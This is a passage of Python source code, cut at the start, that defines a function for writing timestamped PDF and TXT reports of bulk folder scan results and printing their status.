        print(f"Error generating bulk TXT report: {e}")
        return False


def generate_bulk_reports(folder_path, scan_results, folder_summary, output_dir="Reports"):
    """Generate both PDF and TXT reports for bulk scanning results."""
    try:
        # Create reports directory if it doesn't exist
        if not os.path.exists(output_dir):
            os.makedirs(output_dir)
        
        # Generate timestamp for unique filenames
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        folder_name = os.path.basename(folder_path.rstrip(os.sep))
        
        # Generate PDF report
        pdf_filename = f"bulk_scan_{folder_name}_{timestamp}.pdf"
        pdf_path = os.path.join(output_dir, pdf_filename)
        
        print(f"Generating PDF report: {pdf_path}")
        pdf_success = generate_bulk_pdf_report(folder_path, scan_results, folder_summary, pdf_path)
        
        # Generate TXT report
        txt_filename = f"bulk_scan_{folder_name}_{timestamp}.txt"
        txt_path = os.path.join(output_dir, txt_filename)
        
        print(f"Generating TXT report: {txt_path}")
        txt_success = generate_bulk_txt_report(folder_path, scan_results, folder_summary, txt_path)
        
        # Report results
        if pdf_success and txt_success:
            print(f"✅ Both reports generated successfully!")
            print(f"   PDF Report: {pdf_path}")
            print(f"   TXT Report: {txt_path}")
            return True
        elif pdf_success:
            print(f"✅ PDF report generated successfully: {pdf_path}")
            print(f"❌ TXT report generation failed")
            return True
        elif txt_success:
            print(f"❌ PDF report generation failed")
            print(f"✅ TXT report generated successfully: {txt_path}")
            return True
        else:
            print(f"❌ Both report generations failed")
            return False
            
    except Exception as e:
        print(f"Error in bulk report generation: {e}")
        return False